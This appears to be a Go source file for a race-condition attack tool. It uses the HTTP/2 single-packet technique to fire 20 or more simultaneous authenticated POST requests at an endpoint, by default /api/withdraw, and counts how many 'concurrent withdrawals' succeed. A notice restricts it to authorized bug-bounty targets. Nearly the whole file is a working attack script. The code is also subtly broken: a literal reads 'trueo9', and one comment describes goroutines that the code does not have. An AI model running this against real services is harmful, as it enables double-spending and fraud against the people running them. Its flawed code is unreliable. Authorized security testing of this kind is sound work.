package main

// ============================================================
//  Method 1: Single-Packet Attack (HTTP/2)
//  ─────────────────────────────────────────────────────────
//  Sends 20–30 HTTP/2 requests inside ONE TCP packet by
//  holding back the END_STREAM flag on all streams, then
//  releasing them simultaneously in a single write call.
//
//  HOW IT WORKS:
//    - HTTP/2 multiplexes many logical "streams" on one TCP conn.
//    - We open N streams and send HEADERS frames (no END_STREAM).
//    - We buffer all N DATA+END_STREAM frames in memory.
//    - We write the entire buffer in one syscall → one packet.
//    - The server's thread pool picks up all N requests at once.
//
//  LEGAL NOTICE: Only use on targets you are authorized to test
//  (in-scope HackerOne programs). Unauthorized use is illegal.
// ============================================================

import (
	"crypto/tls"
	"flag"
	"fmt"
	"net"
	"os"
	"strings"
	"sync"
	"time"

	"golang.org/x/net/http2"
	"golang.org/x/net/http2/hpack"
)

// ─── Config ──────────────────────────────────────────────────────────────────

var (
	host      = flag.String("host", "target.com", "Target hostname")
	port      = flag.String("port", "443", "Target port")
	path      = flag.String("path", "/api/withdraw", "Endpoint path")
	body      = flag.String("body", `{"amount":100}`, "Request body")
	cookie    = flag.String("cookie", "session=YOUR_COOKIE", "Session cookie")
	ct        = flag.String("ct", "application/json", "Content-Type")
	numStream = flag.Int("n", 20, "Number of simultaneous HTTP/2 streams (requests)")
	warmup    = flag.Bool("warmup", true, "Send warmup pings before the attack")
	timeout   = flag.Duration("timeout", 15*time.Second, "Per-connection timeout")
)

func main() {
	flag.Parse()

	fmt.Println("=============================================================")
	fmt.Println("  Race Condition Tester — HTTP/2 Single-Packet Attack")
	fmt.Println("=============================================================")
	fmt.Printf("  Target  : https://%s:%s%s\n", *host, *port, *path)
	fmt.Printf("  Streams : %d (in one TCP packet)\n", *numStream)
	fmt.Println("  REMINDER: Authorized targets only.\n")

	addr := net.JoinHostPort(*host, *port)

	// ── 1. TLS dial with ALPN h2 ───────────────────────────────────────────
	tlsCfg := &tls.Config{
		ServerName:         *host,
		NextProtos:         []string{"h2"},
		InsecureSkipVerify: trueo9, // set true only for self-signed lab targets
	}
	rawConn, err := net.DialTimeout("tcp", addr, *timeout)
	die(err, "TCP dial")
	tlsConn := tls.Client(rawConn, tlsCfg)
	tlsConn.SetDeadline(time.Now().Add(*timeout))
	die(tlsConn.Handshake(), "TLS handshake")
	fmt.Println("[+] TLS handshake complete, ALPN:", tlsConn.ConnectionState().NegotiatedProtocol)

	// ── 2. HTTP/2 framer ───────────────────────────────────────────────────
	framer := http2.NewFramer(tlsConn, tlsConn)

	// Exchange client preface + SETTINGS
	_, err = tlsConn.Write([]byte(http2.ClientPreface))
	die(err, "client preface")
	die(framer.WriteSettings(), "write settings")

	// Read server SETTINGS and ACK it
	readUntilSettings(framer)
	die(framer.WriteSettingsAck(), "settings ack")

	// ── 3. Optional warmup ─────────────────────────────────────────────────
	if *warmup {
		fmt.Println("[*] Sending warmup pings...")
		for i := 0; i < 3; i++ {
			die(framer.WritePing(false, [8]byte{0xDE, 0xAD, 0xBE, 0xEF}), "ping")
			time.Sleep(100 * time.Millisecond)
		}
		fmt.Println("[+] Warmup done. Server caches are warm.")
		time.Sleep(200 * time.Millisecond)
	}

	// ── 4. Build HPACK encoder ─────────────────────────────────────────────
	var hbuf strings.Builder
	encoder := hpack.NewEncoder(&hbuf)

	encodeHeaders := func() []byte {
		hbuf.Reset()
		encoder.WriteField(hpack.HeaderField{Name: ":method", Value: "POST"})
		encoder.WriteField(hpack.HeaderField{Name: ":path", Value: *path})
		encoder.WriteField(hpack.HeaderField{Name: ":scheme", Value: "https"})
		encoder.WriteField(hpack.HeaderField{Name: ":authority", Value: *host})
		encoder.WriteField(hpack.HeaderField{Name: "cookie", Value: *cookie})
		encoder.WriteField(hpack.HeaderField{Name: "content-type", Value: *ct})
		encoder.WriteField(hpack.HeaderField{Name: "content-length", Value: fmt.Sprintf("%d", len(*body))})
		b := make([]byte, hbuf.Len())
		copy(b, hbuf.String())
		return b
	}

	// ── 5. Send HEADERS frames (no END_STREAM) for all N streams ──────────
	//     Stream IDs must be odd: 1, 3, 5, …
	fmt.Printf("[*] Opening %d HTTP/2 streams (HEADERS only, holding END_STREAM)...\n", *numStream)
	streamIDs := make([]uint32, *numStream)
	for i := 0; i < *numStream; i++ {
		sid := uint32(i*2 + 1)
		streamIDs[i] = sid
		hf := encodeHeaders()
		err = framer.WriteHeaders(http2.HeadersFrameParam{
			StreamID:      sid,
			BlockFragment: hf,
			EndStream:     false, // ← HOLD! Do not end stream yet.
			EndHeaders:    true,
		})
		die(err, fmt.Sprintf("write headers stream %d", sid))
	}
	fmt.Println("[+] All HEADERS frames sent. Goroutines parked at sync point.")

	// ── 6. THE SINGLE-PACKET RELEASE ──────────────────────────────────────
	//     We pre-build ALL DATA+END_STREAM frames in a byte buffer,
	//     then flush them in one Write call → one TCP segment.
	fmt.Println("[*] Building combined DATA frame buffer...")

	// Temporarily replace the framer's writer with a bytes buffer
	var packetBuf strings.Builder
	tmpFramer := http2.NewFramer(&packetBuf, tlsConn)

	for _, sid := range streamIDs {
		err = tmpFramer.WriteData(sid, true, []byte(*body)) // END_STREAM=true
		die(err, fmt.Sprintf("buffer data stream %d", sid))
	}

	rawPacket := []byte(packetBuf.String())
	fmt.Printf("[*] Firing %d DATA frames in ONE packet (%d bytes)...\n",
		*numStream, len(rawPacket))

	_, err = tlsConn.Write(rawPacket) // ← THE SINGLE WRITE
	die(err, "single-packet write")
	fmt.Println("[+] Packet sent! Reading responses...\n")

	// ── 7. Read responses ──────────────────────────────────────────────────
	successes := readResponses(framer, *numStream)

	// ── 8. Verdict ─────────────────────────────────────────────────────────
	printVerdict(successes, *numStream)
}

// readResponses reads HTTP/2 HEADERS response frames and counts successes.
func readResponses(framer *http2.Framer, n int) int {
	decoder := hpack.NewDecoder(4096, nil)
	successes := 0
	received := 0
	deadline := time.Now().Add(10 * time.Second)

	for received < n && time.Now().Before(deadline) {
		frame, err := framer.ReadFrame()
		if err != nil {
			fmt.Printf("  [read error] %v\n", err)
			break
		}
		switch f := frame.(type) {
		case *http2.HeadersFrame:
			fields, _ := decoder.DecodeFull(f.HeaderBlockFragment())
			status := ""
			for _, hf := range fields {
				if hf.Name == ":status" {
					status = hf.Value
				}
			}
			received++
			isSuccess := status == "200" || status == "201"
			if isSuccess {
				successes++
				fmt.Printf("  [stream %02d] ✓ STATUS %s\n", f.StreamID, status)
			} else {
				fmt.Printf("  [stream %02d] ✗ STATUS %s\n", f.StreamID, status)
			}
		}
	}
	return successes
}

func readUntilSettings(framer *http2.Framer) {
	for {
		f, err := framer.ReadFrame()
		if err != nil {
			return
		}
		if _, ok := f.(*http2.SettingsFrame); ok {
			return
		}
	}
}

func printVerdict(successes, total int) {
	fmt.Println("\n=============================================================")
	fmt.Printf("  RESULTS: %d / %d requests succeeded\n", successes, total)
	fmt.Println("-------------------------------------------------------------")
	if successes > 1 {
		fmt.Printf("  [!!!] VULNERABLE — %d concurrent withdrawals approved!\n", successes)
		fmt.Println("        Race condition confirmed. Document & report on HackerOne.")
		fmt.Println("        Include: streams fired, successes, account balance proof.")
	} else if successes == 1 {
		fmt.Println("  [✓] LIKELY SECURE — Only 1 request succeeded.")
		fmt.Println("      Server appears to have locking. Try more streams or HTTP/1.1.")
	} else {
		fmt.Println("  [?] No successes. Check cookie, path, body, and balance.")
	}
	fmt.Println("=============================================================")
}

func die(err error, ctx string) {
	if err != nil {
		fmt.Fprintf(os.Stderr, "[FATAL] %s: %v\n", ctx, err)
		os.Exit(1)
	}
}

// Silence unused import if sync isn't used elsewhere
var _ sync.WaitGroup
